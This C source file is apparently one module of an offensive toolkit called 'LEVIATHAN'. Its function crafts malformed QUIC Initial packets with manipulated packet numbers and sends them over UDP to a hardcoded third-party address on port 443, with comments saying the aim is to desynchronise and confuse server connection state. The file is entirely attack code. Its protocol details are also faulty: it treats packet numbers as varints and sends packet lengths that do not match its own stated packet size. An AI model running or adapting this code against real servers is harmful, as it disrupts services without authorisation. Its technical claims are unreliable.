/*
 * LEVIATHAN — QUIC CONNECTION DESYNC
 *
 * Desynchronizes QUIC connections by manipulating packet numbers
 * and connection IDs to cause connection migration failures.
 *
 * Math:
 *   Packet number: pn = decode_varint(packet_header)
 *   QUIC variable-length integer: 1-8 bytes depending on top bits
 *     00xxxxxx → 1 byte (0-63)
 *     01xxxxxx → 2 bytes (0-16383)
 *     10xxxxxx → 4 bytes (0-1073741823)
 *     11xxxxxx → 8 bytes (full 64-bit)
 */

#include "../include/advanced.h"
#include <winsock2.h>
#include <ws2tcpip.h>

#pragma comment(lib, "ws2_32.lib")

static u64 quic_decode_varint(const u8 *buf, u32 *consumed) {
    if (!buf || !consumed) return 0;
    u8 first = buf[0];
    u32 len;

    if ((first & 0xC0) == 0x00) len = 1;
    else if ((first & 0xC0) == 0x40) len = 2;
    else if ((first & 0xC0) == 0x80) len = 4;
    else len = 8;

    *consumed = len;

    u64 val = 0;
    for (u32 i = 0; i < len; i++) {
        val = (val << 8) | buf[i];
    }
    /* Mask off the length bits */
    if (len == 1) val &= 0x3F;
    else if (len == 2) val &= 0x3FFF;
    else if (len == 4) val &= 0x3FFFFFFF;
    /* 8-byte: no mask needed */

    return val;
}

static u32 quic_encode_varint(u64 val, u8 *out) {
    if (val <= 63) {
        out[0] = (u8)val;
        return 1;
    } else if (val <= 16383) {
        out[0] = (u8)(0x40 | (val >> 8));
        out[1] = (u8)(val & 0xFF);
        return 2;
    } else if (val <= 0x3FFFFFFF) {
        out[0] = (u8)(0x80 | (val >> 24));
        out[1] = (u8)((val >> 16) & 0xFF);
        out[2] = (u8)((val >> 8) & 0xFF);
        out[3] = (u8)(val & 0xFF);
        return 4;
    } else {
        out[0] = 0xC0 | (u8)((val >> 56) & 0x3F);
        for (int i = 7; i >= 1; i--) {
            out[8 - i] = (u8)((val >> (i * 8)) & 0xFF);
        }
        return 8;
    }
}

void ad_quic_desync(void) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    /* Create a UDP socket (QUIC runs over UDP) */
    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) { WSACleanup(); return; }

    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(443);
    inet_pton(AF_INET, "142.250.0.1", &target.sin_addr);

    /* Craft a QUIC Initial packet with desynced packet number */
    u8 packet[1200];  /* QUIC minimum Initial packet size */
    memset(packet, 0, sizeof(packet));

    /* QUIC Long Header (Initial):
     * byte 0: 0xC0 | version-specific flags
     * byte 1-4: version (0x00000001 = QUIC v1)
     * byte 5: DCID length
     * byte 6+: DCID
     * next: SCID length + SCID
     * next: token length + token
     * next: payload length
     * next: packet number (varint)
     * rest: payload */
    packet[0] = 0xC0;  /* Long Header, Initial */
    packet[1] = 0x00; packet[2] = 0x00; packet[3] = 0x00; packet[4] = 0x01;  /* QUIC v1 */

    /* DCID: 8 bytes */
    packet[5] = 8;
    memset(packet + 6, 0xAA, 8);

    /* SCID: 0 bytes */
    packet[14] = 0;

    /* Token: 0 length */
    packet[15] = 0;

    /* Payload length (remaining bytes) */
    u32 payload_len = sizeof(packet) - 17 - 4;
    u8 varint_buf[8];
    u32 varint_len = quic_encode_varint(payload_len, varint_buf);
    memcpy(packet + 16, varint_buf, varint_len);

    /* Packet number: use a very large value to desync
     * This causes the receiver's packet number decoder to
     * update its largest-received PN, making subsequent
     * legitimate packets appear as "old" (truncated) packets */
    u32 pn_consumed;
    u32 pn_offset = 16 + varint_len;
    u32 pn_len = quic_encode_varint(0x3FFFFFFF, packet + pn_offset);  /* max 4-byte PN */

    /* Send the desync packet */
    sendto(sock, (char*)packet, pn_offset + pn_len + 4, 0,
           (struct sockaddr*)&target, sizeof(target));

    /* Send follow-up with a SMALL packet number (0)
     * This causes the server to think it's receiving a very old packet
     * → triggers connection state confusion */
    u8 small_pn_packet[64];
    memcpy(small_pn_packet, packet, pn_offset);
    small_pn_packet[pn_offset] = 0;  /* PN = 0 (1-byte varint) */
    sendto(sock, (char*)small_pn_packet, pn_offset + 1 + 4, 0,
           (struct sockaddr*)&target, sizeof(target));

    closesocket(sock);
    WSACleanup();
    g_state.mod_count++;
}
